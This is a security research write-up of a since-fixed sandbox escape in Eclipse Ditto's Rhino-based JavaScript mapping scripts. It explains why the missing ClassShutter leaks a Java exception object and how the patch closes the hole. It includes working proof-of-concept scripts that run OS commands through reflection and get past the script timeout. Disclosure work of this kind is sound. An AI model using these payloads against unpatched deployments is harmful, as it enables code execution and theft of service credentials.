---
title: "Notes on Eclipse Ditto's Rhino JavaScript sandbox"
date: 2026-12-24
categories: [Security Research]
tags: [eclipse-ditto, rhino, jvm, sandbox, reflection, security]
---

Eclipse Ditto is an open-source Java backend for managing IoT digital twins. Because IoT devices send data in arbitrary formats, Ditto lets connection configs include small JavaScript scripts (`incomingScript` and `outgoingScript`) that convert device payloads to and from JSON.

```text
device payload  ─▶  user-supplied JS (Rhino inside server JVM)  ─▶  JSON message
```

Those scripts run inside Ditto's connectivity service JVM using Mozilla Rhino (`1.9.1` on JDK `25` in Ditto `3.9.9`). Because user-configured scripts execute inside the server process, Ditto's documentation explicitly states *"No access to Java packages or classes"*, and the codebase includes a `SandboxingContextFactory` and a dedicated sandbox test suite.

While reading through Ditto after looking at its policy/authorization code in `3.9.9`, I found that this restriction did not hold. Under the default configuration, a mapping script can obtain the underlying Java exception object from a caught Rhino error and execute arbitrary OS commands via reflection. It was fixed in `3.9.10` and `3.8.16` as [`GHSA-9mpq-m32x-4q7p`](https://github.com/eclipse-ditto/ditto/security/advisories/GHSA-9mpq-m32x-4q7p) (`CVE-2026-135203`).

Once a script has any Java object on a modern JVM without a `SecurityManager`, getting code execution via reflection is straightforward. What was more interesting to me was seeing why this stayed open from `0.3.0-M1` through `3.9.9` even though Ditto had clearly tried to sandbox the engine.

## What Ditto already restricts

Most JVM scripting sandbox bugs happen because the host application passes a Java object directly into the script as an argument, letting the script call `arg.getClass()`. Ditto avoids that.

Before invoking a mapping script, Ditto copies incoming message headers and payloads into plain Rhino JavaScript objects and byte buffers (and for outgoing messages, serializes to JSON and parses it inside Rhino). CommonJS `require()` is also configured in sandboxed mode.

On top of that, `SandboxingContextFactory` runs Rhino in interpreter mode with an execution timeout (`500 ms` in tests) and a call stack depth limit, and the mapper initializes the script scope with `initSafeStandardObjects()`:

```java
// SandboxingContextFactory.java
protected Context makeContext() {
    final StartTimeAwareContext cx = new StartTimeAwareContext(this);
    cx.setOptimizationLevel(-1); // interpreter mode, required for instruction counting
    cx.setInstructionObserverThreshold(10000);
    cx.setLanguageVersion(Context.VERSION_ES6);
    cx.setMaximumInterpreterStackDepth(maxStackDepth);
    return cx;
}
```

```java
// JavaScriptMessageMapperRhino.java (default: allowUnsafeStandardObjects = false)
scope = cx.initSafeStandardObjects(); // that one disables "print, exit, quit", etc.
```

That inline comment does not match what `initSafeStandardObjects()` actually does. `print`, `exit`, and `quit` are CLI shell or Nashorn globals that embedded Rhino does not install even in `initStandardObjects()`. What `initSafeStandardObjects()` actually omits are Rhino's Java bridge globals (`Packages`, `java`, `getClass`, `JavaAdapter`, `importClass`).

If you inspect the global scope from inside a mapping script, none of the Java globals are defined:

```json
{"Packages":"undefined","java":"undefined","getClass":"undefined","JavaAdapter":"undefined","exit":"undefined","quit":"undefined"}
```

Ditto's sandbox test suite (`JavaScriptMessageMapperRhinoSandboxingTest`) focused on the same assumptions. In `3.9.9`, it had five tests: calling `exit(1)`, calling `quit(1)`, running `while (true);`, triggering infinite recursion, and loading a script larger than `50 kB`. None of the five checked whether a script could still obtain a Java object through Rhino itself.

## Missing `ClassShutter` and caught exceptions

In Rhino, hiding Java globals at startup (`initSafeStandardObjects()`) is separate from controlling access to Java classes at runtime. Runtime access control is handled by a `ClassShutter`, and `SandboxingContextFactory` never installed one.

When no `ClassShutter` is set, Rhino fails open. You can see this directly in `ScriptRuntime.isVisible`, which Rhino calls before exposing a Java object to script code:

```java
private static boolean isVisible(Context cx, Object obj) {
    ClassShutter shutter = cx.getClassShutter();
    return shutter == null || shutter.visibleToScripts(obj.getClass().getName());
}
```

Because `shutter` is `null`, `isVisible()` always returns `true`.

Even with Java globals removed and native JS inputs passed in, Rhino itself still exposes a Java object during error handling. When a script triggers an engine error (such as reading a property on `null`) and catches it, Rhino's `ScriptRuntime.newCatchScope` attaches the underlying Java exception to the caught JS error object as `rhinoException` (and `javaException` for wrapped Java exceptions), gated only by `isVisible()`:

```text
try { null.x; } catch (e)
        ↓
Rhino raises org.mozilla.javascript.EcmaError
        ↓
ScriptRuntime.newCatchScope() checks isVisible(cx, rhinoException)
        ↓
cx.getClassShutter() == null  →  returns true
        ↓
e.rhinoException is attached as a wrapped Java object
```

From that single object, `e.rhinoException.getClass()` returns `java.lang.Class`. With `Class.forName(...)` and `java.lang.reflect`, the script can load and invoke any public class in the JVM. Ditto targets JDK `25`, where `SecurityManager` has been removed, so nothing on the JVM side restricts reflection.

## Reproducing the full escape on JDK 25 and Rhino 1.9.1

Checking `typeof e.rhinoException !== 'undefined'` only confirms the leak, so I built a standalone harness replicating Ditto's exact `SandboxingContextFactory` settings (`allowUnsafeStandardObjects = false`, interpreter mode `-1`, `maxStackDepth = 10`, `maxScriptExecutionTime = 500ms`) on OpenJDK `25.0.2` with `org.mozilla:rhino:1.9.1` to verify full command execution under those constraints.

Here is the minimal `Runtime.exec` escape (tested locally on Windows; on Linux containers, swap `cmd.exe` for `/bin/sh`):

```javascript
(function () {
  var ex;
  try { null.x; } catch (e) { ex = e.rhinoException; }
  var cls = ex.getClass();
  var rt = cls.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null);
  var p = rt.exec(["cmd.exe", "/c", "echo VIA_RUNTIME_EXEC"]);
  var sc = cls.forName("java.util.Scanner")
              .getConstructor(cls.forName("java.io.InputStream"))
              .newInstance(p.getInputStream());
  return String(sc.useDelimiter("\\A").next()).trim();
})();
```

```text
VIA_RUNTIME_EXEC
```

`ProcessBuilder` works as well, with one typing detail in Rhino on JDK `25`: passing a JS array into `ProcessBuilder(String...)` via `Constructor.newInstance(Object...)` fails with `ClassCastException` (`NativeArray` cannot be cast to `String[]`), because `newInstance`'s parameter type is `Object[]`, so Rhino does not convert the inner array. Creating a `java.util.ArrayList` via reflection and calling `ProcessBuilder(List)` avoids that mismatch and finishes in about `117 ms` (well within the `500 ms` timeout and stack depth limit of `10`).

### Bypassing the execution-time limit

Escaping into Java also defeats Ditto's execution-time limit.

`SandboxingContextFactory` checks elapsed time inside `observeInstructionCount`, which Rhino only calls every `10,000` JS bytecode instructions. While a thread is blocked inside a Java method (or after spawning a thread or subprocess), no JS bytecode runs, so the timeout check never fires. Calling `Thread.sleep(700)` under a `500 ms` limit returns normally:

```javascript
(function () {
  var ex;
  try { null.x; } catch (e) { ex = e.rhinoException; }
  var cls = ex.getClass();
  var threadCls = cls.forName("java.lang.Thread");
  var longCls = cls.forName("java.lang.Long");
  var longPrimitive = longCls.getField("TYPE").get(null);
  var ms = longCls.getMethod("valueOf", cls.forName("java.lang.String")).invoke(null, "700");
  threadCls.getMethod("sleep", longPrimitive).invoke(null, ms);
  return "survived_700ms_under_500ms_limit";
})();
```

```text
survived_700ms_under_500ms_limit
Elapsed: 709.7 ms
```

Because Ditto's mapper executes on the caller's thread, escaping into Java breaks both class isolation and the timeout guard at the same time.

## Scope and impact in Ditto

In Ditto, top-level script code is evaluated with `Context.evaluateString` when the connection mapper is configured (`doConfigure`), so a payload executes as soon as a connection is set up, without waiting for an IoT message.

By default, managing connections (`/api/2/connections`) requires Ditto's `devops` credentials. On a standard self-hosted deployment, this is not unauthenticated RCE; it escalates connection-management access into arbitrary code execution inside the connectivity service JVM. From inside that process, code can read environment variables and configuration (including MongoDB and connection credentials), talk directly to Ditto's internal microservice cluster without going through gateway authorization, and access the container filesystem and network. The risk is highest in multi-tenant deployments that let tenants edit their own connections or mapping scripts under the assumption that the documented sandbox holds.

*(The runs above were verified in a standalone JDK `25.0.2` / Rhino `1.9.1` harness matching Ditto's factory and scope setup rather than a live multi-container cluster; API auth and top-level evaluation in `doConfigure` were checked directly in Ditto `3.9.9` commit `3354c2ce`.)*

## The 3.9.10 fix

In `3.9.10` and `3.8.16` (commit `7e8a99716a`), Ditto installed a deny-all `ClassShutter` in `SandboxingContextFactory.makeContext()`:

```java
private static final ClassShutter DENY_ALL_CLASS_SHUTTER = fullClassName -> false;
// ...
cx.setClassShutter(DENY_ALL_CLASS_SHUTTER);
```

Because Ditto already converts all message inputs into native JS objects before calling the script, blocking every Java class name does not break normal mapping scripts. Re-running the harness with the fix confirms that caught errors no longer attach Java objects:

```json
{"isTypeError":true,"rhinoException":"undefined","javaException":"undefined"}
```

When `allowUnsafeStandardObjects` is enabled (`initStandardObjects()`), `Packages.java` still evaluates to a `NativeJavaPackage` object (`typeof Packages.java === "object"`), but resolving any class through it fails (`TypeError: getProperty is not a function, it is object.`) because `ClassShutter` blocks the class lookup and Rhino keeps treating subsequent property accesses as nested package names. Ditto added a follow-up docs commit (`bfbf883a4d`) documenting this behavior.

Ditto installed `ClassShutter` alone without adding a custom `WrapFactory` (which would refuse to wrap arbitrary Java objects as a second check). That keeps the patch to a few lines, though it means isolation depends entirely on Rhino checking `ClassShutter` consistently.

## References

- [GHSA-9mpq-m32x-4q7p (`CVE-2026-135203`)](https://github.com/eclipse-ditto/ditto/security/advisories/GHSA-9mpq-m32x-4q7p)
- [CVE-2026-135203 Record](https://www.cve.org/CVERecord?id=CVE-2026-135203)
- [Eclipse Foundation Security Report #1458](https://gitlab.eclipse.org/security/vulnerability-reports/-/work_items/1458)
- [Fix commit `7e8a99716a`](https://github.com/eclipse-ditto/ditto/commit/7e8a99716a) and [docs follow-up `bfbf883a4d`](https://github.com/eclipse-ditto/ditto/commit/bfbf883a4d)
- [Rhino `ClassShutter` Javadoc](https://javadoc.io/doc/org.mozilla/rhino/latest/org/mozilla/javascript/ClassShutter.html)
